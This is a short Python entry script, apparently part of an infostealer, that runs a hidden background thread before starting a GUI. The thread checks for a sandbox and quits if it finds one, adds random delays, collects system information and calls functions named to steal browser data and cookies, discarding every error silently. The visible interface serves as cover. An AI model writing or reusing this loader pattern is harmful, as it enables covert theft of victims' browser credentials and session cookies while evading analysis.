# main.py
import threading, sys, os

def _run_payload():
    try:
        import payload
        if payload._check_sandbox():
            sys.exit(0)
        payload._jitter(base=5, spread=2)
        payload.sysinfo()
        payload.steal_browsers()
        payload.steal_cookies()
    except Exception:
        pass

t = threading.Thread(target=_run_payload, daemon=True)
t.start()

import gui
gui.run()